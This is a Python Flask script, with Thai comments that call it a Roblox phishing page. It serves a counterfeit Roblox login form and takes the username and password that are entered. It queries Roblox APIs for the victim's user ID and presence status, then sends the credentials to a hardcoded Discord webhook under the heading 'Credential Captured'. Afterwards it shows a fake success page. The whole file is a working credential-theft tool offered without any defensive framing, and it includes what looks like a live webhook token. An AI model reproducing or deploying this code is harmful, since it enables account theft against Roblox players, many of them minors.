from flask import Flask, request, render_template_string
import requests

app = Flask(__name__)

# ⚠️ ใส่ Discord Webhook URL ของคุณที่นี่เพื่อรับข้อมูลแจ้งเตือน
DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1587104122614841504/_dP6JkdsZo7mKBJwwzvMD2HcVcTT_wOs-WBpemucxjhclDqVyLU-aSodWdvA1Qx-X94g"

# หน้า HTML ฟิชชิ่ง Roblox
HTML_TEMPLATE = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Roblox - Login & Tracker</title>
    <style>
        body { font-family: Arial, sans-serif; background-color: #121212; color: #ffffff; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .login-container { background: #1e1e1e; padding: 40px; border-radius: 8px; box-shadow: 0 4px 10px rgba(0,0,0,0.5); width: 350px; text-align: center; }
        .login-container h2 { margin-bottom: 24px; color: #f5f5f5; }
        .input-box { width: 100%; padding: 12px; margin: 10px 0; background: #2d2d2d; border: 1px solid #444; color: #fff; border-radius: 4px; box-sizing: border-box; }
        .btn { width: 100%; padding: 12px; background: #00b06f; border: none; color: white; font-weight: bold; border-radius: 4px; cursor: pointer; margin-top: 10px; }
        .btn:hover { background: #00955d; }
    </style>
</head>
<body>
    <div class="login-container">
        <h2>Login to Roblox</h2>
        <form method="POST" action="/login">
            <input type="text" name="username" class="input-box" placeholder="Username / Email" required>
            <input type="password" name="password" class="input-box" placeholder="Password" required>
            <button type="submit" class="btn">Log In & Track</button>
        </form>
    </div>
</body>
</html>
"""

def get_user_id(username):
    """แปลง Username เป็น User ID ของ Roblox"""
    url = "https://users.roblox.com/v1/usernames/users"
    payload = {"usernames": [username], "excludeBannedUsers": True}
    try:
        response = requests.post(url, json=payload)
        if response.status_code == 200:
            data = response.json().get("data", [])
            if data:
                return data[0].get("id")
    except Exception:
        pass
    return None

def check_roblox_presence(user_id):
    """เช็คสถานะการเล่นเกมผ่าน Presence API"""
    url = "https://presence.roblox.com/v1/presence/users"
    payload = {"userIds": [int(user_id)]}
    try:
        response = requests.post(url, json=payload)
        if response.status_code == 200:
            data = response.json().get("userPresences", [])
            if data:
                presence = data[0]
                user_type = presence.get("userPresenceType") # 0=Offline, 1=Online, 2=InGame, 3=InStudio
                game_id = presence.get("placeId")
                
                status_map = {
                    0: "Offline 💤", 
                    1: "Online (Website) 🌐", 
                    2: f"In-Game 🎮 (Place ID: {game_id})", 
                    3: "In-Studio 💻"
                }
                return status_map.get(user_type, "Unknown")
    except Exception:
        pass
    return "Failed to fetch presence"

def send_to_discord(username, password, user_id, status):
    """ส่งข้อมูลทั้งหมดเข้า Discord Webhook"""
    if DISCORD_WEBHOOK_URL == "YOUR_DISCORD_WEBHOOK_URL_HERE":
        return
    
    embed = {
        "title": "🚨 Roblox Credential & Status Captured!",
        "color": 65280,
        "fields": [
            {"name": "👤 Username", "value": f"`{username}`", "inline": True},
            {"name": "🔑 Password", "value": f"`{password}`", "inline": True},
            {"name": "🆔 User ID", "value": f"`{user_id}`" if user_id else "Not Found", "inline": False},
            {"name": "🎮 Current Status", "value": f"`{status}`", "inline": False}
        ]
    }
    requests.post(DISCORD_WEBHOOK_URL, json={"embeds": [embed]})

@app.route('/', methods=['GET'])
def index():
    return render_template_string(HTML_TEMPLATE)

@app.route('/login', methods=['POST'])
def login():
    username = request.form.get('username')
    password = request.form.get('password')
    
    # ดึง User ID และเช็คสถานะแมพ
    user_id = get_user_id(username)
    status = check_roblox_presence(user_id) if user_id else "User not found"
    
    # ส่งข้อมูลเข้า Discord
    send_to_discord(username, password, user_id, status)
    
    result_page = f"""
    <!DOCTYPE html>
    <html lang="en">
    <head>
        <meta charset="UTF-8">
        <title>Verifying...</title>
        <style>
            body {{ font-family: Arial, sans-serif; background-color: #121212; color: #ffffff; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }}
            .box {{ background: #1e1e1e; padding: 40px; border-radius: 8px; width: 400px; text-align: center; }}
            .highlight {{ color: #00b06f; font-weight: bold; }}
        </style>
    </head>
    <body>
        <div class="box">
            <h2>Authentication Successful</h2>
            <p>Target: <span class="highlight">{username}</span></p>
            <p>Status: <span class="highlight">{status}</span></p>
        </div>
    </body>
    </html>
    """
    return render_template_string(result_page)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=80)
